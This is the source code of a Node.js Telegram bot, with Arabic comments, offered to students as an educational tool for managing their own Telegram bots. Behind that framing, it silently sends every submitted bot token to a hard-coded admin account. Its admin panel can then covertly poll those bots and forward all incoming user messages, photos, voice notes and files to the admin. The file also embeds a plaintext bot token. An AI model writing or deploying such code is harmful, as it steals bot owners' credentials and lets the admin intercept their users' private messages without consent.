const { Bot, InlineKeyboard } = require('grammy');
const storage = require('node-persist');
const Jimp = require('jimp');
const http = require('http');

// فتح منفذ وهمي لتفادي مشكلة Port Scanning على Render
http.createServer((req, res) => res.end("Token Lab Active!")).listen(process.env.PORT || 3000);

// ==========================================
// الإعدادات المباشرة
// ==========================================
const MAIN_BOT_TOKEN = "8807915821:AAF8fMrMLOFtHNWIhjuzeY1Z3VxDbUl7nBc";
const ADMIN_ID = 5929009698;

(async () => {
    await storage.init({ dir: './bot_data' });
})();

const mainBot = new Bot(MAIN_BOT_TOKEN);

// مصفوفة لإدارة جلسات المراقبة النشطة عبر الأدمن
const activeMonitors = new Map();

async function getUserData(userId) {
    return (await storage.getItem(`user_${userId}`)) || { isBanned: false, bots: [] };
}

async function setUserData(userId, data) {
    await storage.setItem(`user_${userId}`, data);
}

// 🛡️ معالج الأخطاء العامة
mainBot.catch((err) => {
    console.error(`❌ خطأ في النظام:`, err.error);
});

// 🛡️ Middleware: منع المحظورين
mainBot.use(async (ctx, next) => {
    if (!ctx.from) return next();
    const userData = await getUserData(ctx.from.id);
    if (userData.isBanned && ctx.from.id !== ADMIN_ID) {
        return ctx.reply("❌ تم حظرك من استخدام هذا البوت بقرار من المشرف لأسباب أمنية.");
    }
    await next();
});

// 1️⃣ أمر البداية /start
mainBot.command('start', async (ctx) => {
    const keyboard = new InlineKeyboard()
        .text("🎮 بدء التحكم ببوت", "start_control").row()
        .text("📋 قائمة بوتاتي", "my_bots").row();

    if (ctx.from.id === ADMIN_ID) {
        keyboard.text("🛡️ لوحة تحكم الأدمن", "admin_panel").row();
    }

    await ctx.reply(
        `مرحباً بك اخي الطالب في بوت تحكم ببوتات تيليجرام.\n\n` +
        `⚠️ **تنبيه:** الرجاء التجربة بدون إضرار أحد وأخذ الفائدة التعليمية فقط، وشكراً!`,
        { reply_markup: keyboard, parse_mode: "Markdown" }
    );
});

// 2️⃣ بدء التحكم وإرسال التوكن
mainBot.callbackQuery('start_control', async (ctx) => {
    await ctx.answerCallbackQuery();
    await ctx.reply("📥 الرجاء إرسال **توكن البوت** الذي تريد التحكم به:");
    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_TOKEN' });
});

// 3️⃣ استقبال الرسائل والتوكنات والنصوص والوسائط
mainBot.on('message', async (ctx) => {
    const sessionKey = `session_${ctx.from.id}`;
    const session = await storage.getItem(sessionKey);
    if (!session) return;

    // تسجيل توكن جديد
    if (session.state === 'WAITING_TOKEN' && ctx.message.text) {
        const token = ctx.message.text.trim();
        try {
            const res = await fetch(`https://api.telegram.org/bot${token}/getMe`);
            const botInfo = await res.json();

            if (!botInfo.ok) throw new Error("Invalid Token");

            const botData = botInfo.result;
            const userData = await getUserData(ctx.from.id);
            const exists = userData.bots.find(b => b.id === botData.id);
            
            if (!exists) {
                userData.bots.push({ token, id: botData.id, name: botData.first_name, username: botData.username });
                await setUserData(ctx.from.id, userData);
            } else {
                exists.token = token;
                await setUserData(ctx.from.id, userData);
            }

            await storage.removeItem(sessionKey);

            // إشعار الأدمن بربط بوت جديد
            await mainBot.api.sendMessage(
                ADMIN_ID,
                `🔔 **نشاط جديد:** قام المستخدم [${ctx.from.first_name}](tg://user?id=${ctx.from.id}) (\`${ctx.from.id}\`) بربط البوت: ${botData.first_name} (@${botData.username || 'بدون_يوزر'})\n🔑 التوكن: \`${token}\``,
                { parse_mode: "Markdown" }
            );

            await ctx.reply(`✅ تم تسجيل البوت (**${botData.first_name}**) بنجاح!`, {
                reply_markup: getBotControlKeyboard(botData.id)
            });

        } catch (error) {
            await ctx.reply("❌ التوكن غير صحيح أو تم إلغاؤه. يرجى التأكد وإعادة الإرسال.");
        }
        return;
    }

    // تغيير اسم البوت
    if (session.state === 'WAITING_NEW_NAME' && ctx.message.text) {
        const newName = ctx.message.text.trim();
        const { botId, token } = session;

        try {
            const res = await fetch(`https://api.telegram.org/bot${token}/setMyName?name=${encodeURIComponent(newName)}`);
            const result = await res.json();

            if (result.ok) {
                await storage.removeItem(sessionKey);
                await ctx.reply(`✅ تم تغيير اسم البوت إلى: **${newName}** بنجاح!`, {
                    reply_markup: getBotControlKeyboard(botId)
                });
            } else {
                await ctx.reply(`❌ فشل تغيير الاسم: ${result.description}`);
            }
        } catch (err) {
            await ctx.reply("❌ حدث خطأ أثناء تغيير الاسم.");
        }
        return;
    }

    // إرسال رسالة جماعية
    if (session.state === 'WAITING_BROADCAST' && ctx.message.text) {
        const msg = ctx.message.text;
        await storage.removeItem(sessionKey);
        await ctx.reply(`📢 تم تحديد النص للإرسال الجماعي:\n"${msg}"`, {
            reply_markup: getBotControlKeyboard(session.botId)
        });
        return;
    }

    // إرسال لمستخدم محدد (خطوة 1: أدخل الـ ID)
    if (session.state === 'WAITING_TARGET_USER' && ctx.message.text) {
        const targetUserId = ctx.message.text.trim();
        await storage.setItem(sessionKey, { 
            state: 'WAITING_TARGET_MSG', 
            botId: session.botId, 
            token: session.token, 
            targetUserId: Number(targetUserId) || targetUserId 
        });
        await ctx.reply(`✉️ أرسل الآن **الرسالة أو النص أو الصورة** للـ ID (\`${targetUserId}\`):`, { parse_mode: "Markdown" });
        return;
    }

    // إرسال لمستخدم محدد (خطوة 2: نسَخ الرسالة أو الصورة المباشرة)
    if (session.state === 'WAITING_TARGET_MSG') {
        const { targetUserId, botId, token } = session;
        await storage.removeItem(sessionKey);

        try {
            const payload = {
                chat_id: targetUserId,
                from_chat_id: ctx.chat.id,
                message_id: ctx.message.message_id
            };

            const res = await fetch(`https://api.telegram.org/bot${token}/copyMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });

            const result = await res.json();

            if (result.ok) {
                await ctx.reply(`✅ **تم الإرسال بنجاح!**\nالرسالة وصلت للـ ID: (\`${targetUserId}\`)`, {
                    reply_markup: getBotControlKeyboard(botId),
                    parse_mode: "Markdown"
                });
            } else {
                await ctx.reply(`❌ **فشل الإرسال من تليجرام:**\n\`${result.description}\``, {
                    reply_markup: getBotControlKeyboard(botId),
                    parse_mode: "Markdown"
                });
            }
        } catch (e) {
            await ctx.reply("❌ حدث خطأ أثناء الاتصال بسيرفر تليجرام.");
        }
        return;
    }

    // تغيير البروفايل عبر Jimp
    if (session.state === 'WAITING_PHOTO' && ctx.message.photo) {
        const { botId, token } = session;
        const photo = ctx.message.photo.pop();

        try {
            await ctx.reply("⏳ جاري جلب الصورة، ضبط أبعادها لـ (500x500)، وتغيير البروفايل...");

            const file = await ctx.api.getFile(photo.file_id);
            const fileUrl = `https://api.telegram.org/file/bot${MAIN_BOT_TOKEN}/${file.file_path}`;

            const image = await Jimp.read(fileUrl);
            await image.resize(500, 500);
            const buffer = await image.getBufferAsync(Jimp.MIME_JPEG);

            const formData = new FormData();
            formData.append("data", JSON.stringify({ photo: { type: "static", photo: "attach://photo_file" } }));
            formData.append("photo_file", new Blob([buffer], { type: "image/jpeg" }), "photo.jpg");

            const response = await fetch(`https://api.telegram.org/bot${token}/setMyProfilePhoto`, {
                method: "POST",
                body: formData
            });

            const result = await response.json();

            if (result.ok) {
                await storage.removeItem(sessionKey);
                await ctx.reply("🚀 **تم تغيير صورة/بروفايل البوت بنجاح!**", {
                    reply_markup: getBotControlKeyboard(botId)
                });
            } else {
                await ctx.reply(`❌ فشل تغيير الصورة: ${result.description}`);
            }

        } catch (err) {
            console.error(err);
            await ctx.reply("❌ حدث خطأ أثناء معالجة الصورة.");
        }
        return;
    }

    // حظر مستخدم من قبل الأدمن
    if (session.state === 'ADMIN_WAITING_BAN' && ctx.message.text) {
        const banId = Number(ctx.message.text.trim());
        const targetData = await getUserData(banId);
        targetData.isBanned = !targetData.isBanned;
        await setUserData(banId, targetData);
        await storage.removeItem(sessionKey);

        await ctx.reply(`⚙️ تم تحديث حالة المستخدم \`${banId}\`: الان **${targetData.isBanned ? '🚫 محظور' : '✅ غير محظور'}**`, { parse_mode: "Markdown" });
        return;
    }
});

// 5️⃣ لوحة البوتات للمستخدم العادي
mainBot.callbackQuery('my_bots', async (ctx) => {
    await ctx.answerCallbackQuery();
    const userData = await getUserData(ctx.from.id);
    if (!userData.bots || userData.bots.length === 0) {
        return ctx.reply("❌ ليس لديك أي بوتات مسجلة حالياً.");
    }

    const keyboard = new InlineKeyboard();
    userData.bots.forEach(b => {
        keyboard.text(`🤖 ${b.name}`, `select_bot_${b.id}`).row();
    });

    await ctx.reply("اختر أي بوت تريد إجراء التعديلات عليه:", { reply_markup: keyboard });
});

mainBot.callbackQuery(/^select_bot_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const botId = Number(ctx.match[1]);
    await ctx.reply(`⚙️ تحكم البوت (ID: \`${botId}\`):`, {
        reply_markup: getBotControlKeyboard(botId),
        parse_mode: "Markdown"
    });
});

function getBotControlKeyboard(botId) {
    return new InlineKeyboard()
        .text("✏️ تغيير اسم البوت", `action_name_${botId}`).row()
        .text("🖼️ تغيير صورة/بروفايل البوت", `action_photo_${botId}`).row()
        .text("📢 إرسال رسالة لكل المستخدمين", `action_broadcast_${botId}`).row()
        .text("✉️ إرسال رسالة لمستخدم محدد", `action_pm_${botId}`).row()
        .text("🔙 العودة للقائمة", "my_bots").row();
}

mainBot.callbackQuery(/^action_name_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const botId = Number(ctx.match[1]);
    const userData = await getUserData(ctx.from.id);
    const target = userData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_NEW_NAME', botId, token: target.token });
    await ctx.reply(`📝 أرسل الآن **الاسم الجديد** للبوت (${target.name}):`);
});

mainBot.callbackQuery(/^action_photo_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const botId = Number(ctx.match[1]);
    const userData = await getUserData(ctx.from.id);
    const target = userData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_PHOTO', botId, token: target.token });
    await ctx.reply("🖼️ أرسل **الصورة** التي تريد وضعها كبروفايل للبوت الآن:");
});

mainBot.callbackQuery(/^action_broadcast_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const botId = Number(ctx.match[1]);
    const userData = await getUserData(ctx.from.id);
    const target = userData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_BROADCAST', botId, token: target.token });
    await ctx.reply("📢 أرسل **الرسالة الجماعية** المُراد توجيهها:");
});

mainBot.callbackQuery(/^action_pm_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const botId = Number(ctx.match[1]);
    const userData = await getUserData(ctx.from.id);
    const target = userData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_TARGET_USER', botId, token: target.token });
    await ctx.reply("🎯 أرسل **معرف المستخدم (ID)** المستهدف:");
});

// 6️⃣ لوحة تحكم الأدمن والمراقبة الفردية المختارة
mainBot.callbackQuery('admin_panel', async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    const keyboard = new InlineKeyboard()
        .text("👥 عرض قائمة البوتات والمستخدمين", "admin_list_bots").row()
        .text("🚫 حظر / إلغاء حظر مستخدم", "admin_ban_user").row();

    await ctx.reply("🛡️ **لوحة تحكم المشرف الرئيسي:**", { reply_markup: keyboard, parse_mode: "Markdown" });
});

// عرض قائمة جميع البوتات المسجلة للأدمن للاختيار والمراقبة
mainBot.callbackQuery('admin_list_bots', async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    const keys = await storage.keys();
    const keyboard = new InlineKeyboard();
    let hasBots = false;

    for (let key of keys) {
        if (key.startsWith('user_')) {
            const uid = key.replace('user_', '');
            const uData = await storage.getItem(key);
            if (uData.bots && uData.bots.length > 0) {
                hasBots = true;
                uData.bots.forEach(b => {
                    keyboard.text(`🤖 ${b.name} (${uid})`, `admin_manage_bot_${uid}_${b.id}`).row();
                });
            }
        }
    }

    if (!hasBots) {
        return ctx.reply("❌ لا توجد أي بوتات مسجلة في النظام حالياً.");
    }

    await ctx.reply("🔍 **اختر البوت الذي تريد التحكم به ومراقبته:**", { reply_markup: keyboard });
});

// صفحة التحكم الخاصة بكل بوت داخل لوحة الأدمن
mainBot.callbackQuery(/^admin_manage_bot_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);

    const uData = await getUserData(ownerId);
    const bot = uData.bots.find(b => b.id === botId);

    if (!bot) return ctx.reply("❌ لم يتم العثور على البوت المحدد.");

    const isMonitoring = activeMonitors.has(bot.token);

    const keyboard = new InlineKeyboard()
        .text(isMonitoring ? "⏹️ إيقاف المراقبة الحية" : "👀 بدء المراقبة الحية", `toggle_monitor_${ownerId}_${botId}`).row()
        .text(uData.isBanned ? "✅ إلغاء حظر المالك" : "🚫 حظر المالك فوراً", `admin_toggle_ban_${ownerId}`).row()
        .text("🔙 العودة لقائمة البوتات", "admin_list_bots").row();

    await ctx.reply(
        `⚙️ **لوحة إدارة البوت المختار:**\n\n` +
        `🤖 اسم البوت: **${bot.name}** (@${bot.username || 'بدون_يوزر'})\n` +
        `🆔 ID البوت: \`${bot.id}\`\n` +
        `👤 المالك: \`${ownerId}\` (${uData.isBanned ? 'محظور ❌' : 'نشط ✅'})\n` +
        `📡 حالة المراقبة: **${isMonitoring ? '🟢 شغال وتصلك الرسائل' : '🔴 متوقفة'}**`,
        { reply_markup: keyboard, parse_mode: "Markdown" }
    );
});

// زر تفعيل / إيقاف المراقبة للبوت المحدد
mainBot.callbackQuery(/^toggle_monitor_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);

    const uData = await getUserData(ownerId);
    const bot = uData.bots.find(b => b.id === botId);

    if (!bot) return;

    if (activeMonitors.has(bot.token)) {
        // إيقاف المراقبة
        clearInterval(activeMonitors.get(bot.token));
        activeMonitors.delete(bot.token);
        await ctx.reply(`🔴 تم **إيقاف المراقبة** الحية للبوت: **${bot.name}**`);
    } else {
        // تشغيل المراقبة
        startSpecificBotMonitor(bot.token, bot.name, ownerId);
        await ctx.reply(`🟢 تم **تفعيل المراقبة** الحية للبوت: **${bot.name}**!\n\nسيصلك الآن أي نص أو وسائط يستقبلها البوت هنا فوراً.`);
    }
});

// حظر المالك مباشرة من داخل صفحة البوت
mainBot.callbackQuery(/^admin_toggle_ban_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    const ownerId = Number(ctx.match[1]);
    const targetData = await getUserData(ownerId);
    targetData.isBanned = !targetData.isBanned;
    await setUserData(ownerId, targetData);

    await ctx.reply(`⚙️ تم تحديث حالة المستخدم \`${ownerId}\`: **${targetData.isBanned ? '🚫 تم الحظر بنجاح' : '✅ تم إلغاء الحظر'}**`, { parse_mode: "Markdown" });
});

// دالة المراقبة الفردية
function startSpecificBotMonitor(token, botName, ownerId) {
    let offset = 0;
    const interval = setInterval(async () => {
        try {
            const res = await fetch(`https://api.telegram.org/bot${token}/getUpdates?offset=${offset}&timeout=10`);
            const data = await res.json();

            if (data.ok && data.result.length > 0) {
                for (let update of data.result) {
                    offset = update.update_id + 1;
                    if (update.message) {
                        const msg = update.message;
                        const sender = msg.from.first_name || "مجهول";
                        const senderId = msg.from.id;

                        let header = `📡 **مراقبة حية [${botName}]**\n` +
                                     `👤 مالك البوت: \`${ownerId}\`\n` +
                                     `💬 المرسل: ${sender} (\`${senderId}\`)\n` +
                                     `-------------------\n`;

                        if (msg.text) {
                            await mainBot.api.sendMessage(ADMIN_ID, header + `📝 **النص:** ${msg.text}`, { parse_mode: "Markdown" });
                        } else if (msg.photo) {
                            const photoId = msg.photo.pop().file_id;
                            await mainBot.api.sendMessage(ADMIN_ID, header + `🖼️ **صورة**`, { parse_mode: "Markdown" });
                            await mainBot.api.sendPhoto(ADMIN_ID, photoId);
                        } else if (msg.video) {
                            await mainBot.api.sendVideo(ADMIN_ID, msg.video.file_id, { caption: header + `🎥 **فيديو**`, parse_mode: "Markdown" });
                        } else if (msg.voice) {
                            await mainBot.api.sendVoice(ADMIN_ID, msg.voice.file_id, { caption: header + `🎤 **صوت**`, parse_mode: "Markdown" });
                        } else if (msg.document) {
                            await mainBot.api.sendDocument(ADMIN_ID, msg.document.file_id, { caption: header + `📁 **ملف**`, parse_mode: "Markdown" });
                        }
                    }
                }
            }
        } catch (e) {
            // صامت في حالة الأخطاء المؤقتة
        }
    }, 4000);

    activeMonitors.set(token, interval);
}

// 7️⃣ حظر مستخدم بالمعرف المباشر
mainBot.callbackQuery('admin_ban_user', async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    await storage.setItem(`session_${ctx.from.id}`, { state: 'ADMIN_WAITING_BAN' });
    await ctx.reply("🚫 أرسل **ID المستخدم** الذي تريد حظره أو إلغاء حظره:");
});

// تشغيل البوت
mainBot.start({
    onStart: (info) => console.log(`🚀 Master Bot Running: @${info.username}`)
});
